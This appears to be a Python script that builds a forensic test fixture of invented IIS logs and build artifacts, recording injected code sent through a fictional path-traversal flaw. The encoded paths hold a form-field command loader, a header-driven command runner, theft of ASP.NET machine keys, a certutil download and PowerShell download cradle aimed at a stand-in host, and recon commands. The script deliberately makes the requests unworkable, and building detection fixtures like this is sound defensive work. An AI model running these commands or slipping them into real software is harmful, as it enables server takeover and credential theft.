#!/usr/bin/env python3
"""Write the fixture nemesiis: what an IIS server kept of injected code.

    scripts/nemesiis.py internal/evidencetest/testdata/nemesiis

It writes the files into the folder named, which exists, and their times
beside it, as <folder>.times.json. Every value is made up. The lines of each
code follow docs/research/nemesiis/injected-code.md. No request works as
written: each lacks the session token and the query the flaw needs, is far
shorter than it needs, has three of the seven or eight steps of its traversal
and names a component folder that does not exist.
"""
import base64
import json
import struct
import sys

out = sys.argv[1]
LS = "\u2028"
OPEN, CLOSE = "\u201c", "\u201d"
SERVER = "192.0.2.20"
UA = ("Mozilla/5.0+(Windows+NT+10.0;+Win64;+x64)+AppleWebKit/537.36+(KHTML,+like+Gecko)"
      "+Chrome/142.0.0.0+Safari/537.36")
POC = "nemesiis-cve-2026-142748-poc"
FOLDERS = [
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_0123456789abcdef",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15805.0_none_89abcdef01234567",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.1_none_fedcba9876543210",
]
RESPONSE = "Dim r=HttpContext.Current.Response"


def lines(statements, token="", nonce=""):
    """The lines a path injects: those that hold the code in place, and the code between them."""
    return ([token + ":" + CLOSE + ",1)", "#If P=0", "End Sub", "Shared Sub New"] + statements
            + ["End Sub", "Sub R(__ctrl)", "#Const P=1", "#EndIf", "'" + nonce])


def path(statements, folder=FOLDERS[0], token="", nonce=""):
    """The path of a request that carries statements, as the server decodes it."""
    return "/" + LS.join(lines(statements, token, nonce)) + "/.../.../.../Windows/WinSxS/" + folder + "/default.aspx"


def q(text):
    return OPEN + text + CLOSE


def built(text):
    """A string as code writes it in a path: a slash and an angle bracket each by its
    number, and a backslash as the slash the server turns back into one."""
    text = text.replace("\\", "\x00")
    parts, plain = [], ""
    for ch in text:
        if ch in "/<>|":
            if plain:
                parts.append(q(plain))
            parts.append("Chr(" + str(ord(ch)) + ")")
            plain = ""
        else:
            plain += ch
    if plain:
        parts.append(q(plain))
    return "&".join(parts).replace("\x00", "/")


def start(program, arguments=None):
    if arguments is None:
        return ["Diagnostics.Process.Start(" + q(program) + ")"]
    return ["Diagnostics.Process.Start(" + q(program) + "," + built(arguments) + ")"]


def loader(name):
    """Code that runs what a field of the request holds and keeps what it puts out in a file."""
    return ["Dim c=HttpContext.Current.Request.Form(" + q("c") + ")",
            "CreateObject(" + q("WScript.Shell") + ").Run(" + q("cmd.exe ") + "&Chr(47)&" + q("c ") + "&c&" + q(" ")
            + "&Chr(62)&" + q(" C:/Windows/TEMP/" + name + " 2") + "&Chr(62)&Chr(38)&" + q("1") + ",0,True)"]


def back(name):
    """Code that writes a file into the response."""
    return [RESPONSE, "r.Write(IO.File.ReadAllText(" + q("C:/Windows/TEMP/" + name) + ")):r.End"]


MARKER = [RESPONSE, "r.Write(" + q("NEMESIIS-R") + ")", "r.Write(" + q("CE:") + ")", "r.Write(System.Environment.MachineName)",
          "r.Headers(" + q("X-NemesIIS") + ")=" + q("4f9a01bc"), "r.Flush", "r.End"]
PROBE = [RESPONSE, "r.Write(" + q("NEMESIIS-RCE:") + "&" + q("0001d0a9") + "&" + q(":") + "&System.Environment.MachineName)", "r.End"]
WHO = start("whoami.exe") + start("hostname.exe")
HEADER = [RESPONSE, "Dim o=CreateObject(" + q("WScript.Shell") + ").Exec(HttpContext.Current.Request.Headers(" + q("X-Cmd") + "))",
          "r.Write(o.StdOut.ReadAll()):r.End"]
AUTOGEN = [RESPONSE, "r.Headers(" + q("X-VulTriggered") + ")=" + q("True"),
           "r.BinaryWrite(GetType(HttpRuntime).GetField(" + q("s_autogenKeys") + ",40).GetValue(Nothing))", "r.End"]
KEYS = start("cmd.exe", "/c reg query HKLM\\SOFTWARE\\Microsoft\\ASP.NET\\4.0.30319.0\\AutoGenKeys /s")
FETCH = start("cmd.exe", "/c certutil -urlcache -split -f http://198.51.100.200:8008/gp.exe C:\\Windows\\Temp\\gp.exe")
CRADLE = start("powershell", "-nop -w hidden -c iex(irm('http:{0}{0}198.51.100.200:8008{0}x'-f[char]47))")
ENCODED = start("powershell.exe", "-nop -w hidden -enc "
                + base64.b64encode("whoami /priv".encode("utf-16-le")).decode())
MARK = start("cmd.exe", "/c echo artex-7421")
TASKS = start("cmd.exe", "/c tasklist")
PORTS = start("cmd.exe", "/c netstat -ano")
USERS = start("cmd.exe", "/c net user")

A, B, C, W = "198.51.100.23", "203.0.113.77", "203.0.113.9", "198.51.100.88"
V1, V2 = "192.0.2.14", "192.0.2.61"

rows = [
    ("13:58:02", "GET", "/", V1, UA, 200, 31),
    ("13:58:02", "GET", "/Content/site.css", V1, UA, 200, 4),
    ("13:58:03", "GET", "/favicon.ico", V1, UA, 404, 2),
    ("13:59:40", "GET", "/default.aspx", V2, UA, 200, 18),
    ("14:02:11", "GET", path(MARKER, FOLDERS[1]), A, POC, 404, 3),
    ("14:02:11", "GET", path(MARKER, FOLDERS[2]), A, POC, 404, 2),
    ("14:02:12", "GET", path(MARKER), A, POC, 200, 1840),
    ("14:06:44", "GET", path(PROBE, FOLDERS[2], nonce="9e36a918"), W, None, 404, 2),
    ("14:06:44", "GET", path(PROBE, nonce="9e36a918"), W, None, 200, 1711),
    ("14:10:27", "GET", "/Content/site.css", V2, UA, 304, 2),
    ("14:20:41", "GET", path(WHO, FOLDERS[1]), B, None, 404, 2),
    ("14:20:42", "GET", path(WHO), B, None, 200, 1590),
    ("14:21:07", "POST", path(loader("o_k3x9qa.txt")), B, None, 500, 1612),
    ("14:21:09", "GET", path(back("o_k3x9qa.txt")), B, None, 200, 1344),
    ("14:21:31", "POST", path(loader("o_m2p7vd.txt")), B, None, 500, 1403),
    ("14:21:33", "GET", path(back("o_m2p7vd.txt")), B, None, 200, 1298),
    ("14:22:10", "GET", path(AUTOGEN), B, None, 200, 1377),
    ("14:22:41", "GET", path(KEYS), B, None, 500, 1290),
    ("14:24:50", "GET", "/", V1, UA, 200, 22),
    ("14:25:02", "GET", path(FETCH), B, None, 500, 1451),
    ("14:27:40", "GET", path(CRADLE), B, None, 500, 1296),
    ("14:28:05", "GET", path(HEADER, token="Kq3xWa"), B, "Mozilla/5.0", 200, 1310),
    ("14:28:19", "GET", path(HEADER, token="Zt81Lm"), B, "Mozilla/5.0", 200, 1287),
    ("14:28:44", "GET", path(HEADER, token="Pd04Vy"), B, "Mozilla/5.0", 200, 1302),
    ("14:29:30", "GET", path(ENCODED), B, None, 500, 1502),
    ("14:40:12", "GET", path(MARK), C, None, 500, 1288),
    ("14:40:19", "GET", path(TASKS), C, None, 500, 1304),
    ("14:40:26", "GET", path(PORTS), C, None, 500, 1299),
    ("14:40:31", "GET", path(USERS), C, None, 500, 1312),
    ("14:52:08", "GET", "/default.aspx", V1, UA, 200, 15),
]

log = ["#Software: Microsoft Internet Information Services 10.0", "#Version: 1.0", "#Date: 2026-12-09 13:58:02",
       "#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent)"
       " cs(Referer) sc-status sc-substatus sc-win32-status time-taken"]
for at, method, stem, client, agent, status, taken in rows:
    log.append(" ".join(["2026-12-09", at, SERVER, method, stem.replace(" ", "+"), "-", "443", "-", client,
                         agent or "-", "-", str(status), "0", "0", str(taken)]))
with open(out + "/u_ex261209.log", "w", encoding="utf-8", newline="") as f:
    f.write("\r\n".join(log) + "\r\n")


def sent(text):
    """A path as a client sends it with each character by its number, which HTTP.sys
    refuses and the error log copies."""
    return (text.replace("%", "%25").replace(" ", "%20").replace("#", "%23").replace(LS, "%u2028")
            .replace(OPEN, "%u201c").replace(CLOSE, "%u201d"))


def encoded(text):
    """A path as a client sends it, in UTF-8."""
    return (text.replace("%", "%25").replace(" ", "%20").replace("#", "%23").replace(LS, "%E2%80%A8")
            .replace(OPEN, "%E2%80%9C").replace(CLOSE, "%E2%80%9D"))


GROUP = start("cmd.exe", "/c net localgroup administrators")
STOP = start("cmd.exe", "/c taskkill /f /im w3wp.exe")
# The fields of a request of the error log after its time: the client and its port, the method,
# the target, the status, the site, the reason and the queue.
errors = [
    ("13:40:02", V2, 50112, "-", "-", "-", "-", "Timer_ConnectionIdle", "-"),
    ("14:02:10", A, 41822, "GET", sent(path(MARKER, FOLDERS[1])), "400", "-", "URL", "-"),
    ("14:20:58", B, 52011, "GET", sent(path(WHO, FOLDERS[2])), "400", "-", "URL", "-"),
    ("14:21:02", B, 52012, "GET", sent(path(WHO, FOLDERS[2])), "400", "-", "URL", "-"),
    ("14:31:40", B, 52290, "GET", sent(path(GROUP)), "400", "-", "BadRequest", "-"),
    ("14:41:05", C, 40710, "GET", encoded(path(STOP)), "-", "1", "Connection_Abandoned_By_AppPool", "DefaultAppPool"),
]
rejected = ["#Software: Microsoft HTTP API 2.0", "#Version: 1.0", "#Date: 2026-12-09 13:40:02",
            "#Fields: date time c-ip c-port s-ip s-port cs-version cs-method cs-uri streamid streamid_ex sc-status"
            " s-siteid s-reason s-queuename transport fault-code extended-fault-code"]
for at, client, port, method, target, status, site, reason, queue in errors:
    version = "HTTP/1.1" if method != "-" else "-"
    rejected.append(" ".join(["2026-12-09", at, client, str(port), SERVER, "443", version, method, target, "-", "-",
                              status, site, reason, queue, "TCP", "-", "-"]))
with open(out + "/httperr1.log", "w", encoding="utf-8", newline="") as f:
    f.write("\r\n".join(rejected) + "\r\n")


def assembly(virtual, literals):
    """A file of the shape of an assembly, which is none: it holds the path of the page
    and the string literals of the code as user strings."""
    def blob(text):
        data = text.encode("utf-16-le")
        length = len(data) + 1
        if length < 0x80:
            return bytes([length]) + data + b"\x00"
        assert length < 0x4000
        return bytes([0x80 | length >> 8, length & 0xff]) + data + b"\x01"
    head = b"MZ" + b"\x90\x00" + bytes(60) + b"PE\x00\x00" + bytes(124)
    meta = b"BSJB" + struct.pack("<HHI", 1, 1, 0) + struct.pack("<I", 12) + b"v4.0.30319\x00\x00"
    strings = (b"#Strings\x00" + b"\x00<Module>\x00default_aspx\x00ASP\x00.cctor\x00"
               b"App_Web_default.aspx.cdcab7d2.kq3xw0ah.dll\x00HttpContext\x00get_Current\x00get_Request\x00get_Form\x00")
    return head + meta + strings + b"#US\x00" + b"\x00" + b"".join(blob(t) for t in [virtual] + literals) + bytes(16)


ran = path(loader("o_k3x9qa.txt"))
# What the compiler makes of the literals of the code: those joined by a character it knows are one.
with open(out + "/App_Web_default.aspx.cdcab7d2.kq3xw0ah.dll", "wb") as f:
    f.write(assembly("~" + ran, ["c", "WScript.Shell", "cmd.exe /c ", " > C:\\Windows\\TEMP\\o_k3x9qa.txt 2>&1", "Run"]))

compiled = ('<?xml version="1.0" encoding="utf-8"?>\r\n'
            '<preserve resultType="3" virtualPath="{0}" hash="ffffffffe1b0c9a4" filehash="2c7d09e5f1a3b680"'
            ' flags="110000" assembly="App_Web_default.aspx.cdcab7d2.kq3xw0ah" type="ASP.default_aspx">\r\n'
            '    <filedeps>\r\n        <filedep name="{0}" />\r\n    </filedeps>\r\n</preserve>')
escaped = ran.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;").replace('"', "&quot;")
with open(out + "/default.aspx.cdcab7d2.compiled", "w", encoding="utf-8-sig", newline="") as f:
    f.write(compiled.format(escaped))

# The line directive holds the path on disk, where each slash of the request is a backslash.
disk = "C:\\inetpub\\wwwroot" + ran.replace("/", "\\")
source = ["'------------------------------------------------------------------------------",
          "' <auto-generated>", "'     This code was generated by a tool.", "' </auto-generated>",
          "'------------------------------------------------------------------------------", "",
          "Option Strict Off", "Option Explicit On", "", "Namespace ASP", "",
          "    Public Class default_aspx", "        Inherits Global.System.Web.UI.Page", "",
          "        Private Sub __BuildControlTree(ByVal __ctrl As default_aspx)", "",
          '#ExternalSource("' + disk + '",1)', "            Dim __parser As System.Web.UI.IParserAccessor = __ctrl",
          "#End ExternalSource", "        End Sub", "    End Class", "End Namespace"]
with open(out + "/App_Web_default.aspx.cdcab7d2.kq3xw0ah.0.vb", "w", encoding="utf-8-sig", newline="") as f:
    f.write("\r\n".join(source) + "\r\n")

with open(out + "/o_k3x9qa.txt", "w", encoding="utf-8", newline="") as f:
    f.write("iis apppool\\defaultapppool\r\n")
with open(out + "/o_m2p7vd.txt", "w", encoding="utf-8", newline="") as f:
    f.write("WEB01\r\n\r\nWindows IP Configuration\r\n\r\n   Host Name . . . . . . . . . . . . : WEB01\r\n"
            "   Primary Dns Suffix  . . . . . . . : corp.example.com\r\n\r\nEthernet adapter Ethernet0:\r\n\r\n"
            "   IPv4 Address. . . . . . . . . . . : 192.0.2.20(Preferred)\r\n"
            "   Subnet Mask . . . . . . . . . . . : 255.255.255.0\r\n"
            "   Default Gateway . . . . . . . . . : 192.0.2.1\r\n")

times = {"u_ex261209.log": "2026-12-09T14:52:11Z", "httperr1.log": "2026-12-09T14:41:08Z", "App_Web_default.aspx.cdcab7d2.kq3xw0ah.dll": "2026-12-09T14:21:08Z",
         "default.aspx.cdcab7d2.compiled": "2026-12-09T14:21:08Z", "App_Web_default.aspx.cdcab7d2.kq3xw0ah.0.vb": "2026-12-09T14:21:07Z",
         "o_k3x9qa.txt": "2026-12-09T14:21:08Z", "o_m2p7vd.txt": "2026-12-09T14:21:32Z"}
with open(out + ".times.json", "w", encoding="utf-8") as f:
    json.dump(dict(sorted(times.items())), f, indent=2)
    f.write("\n")
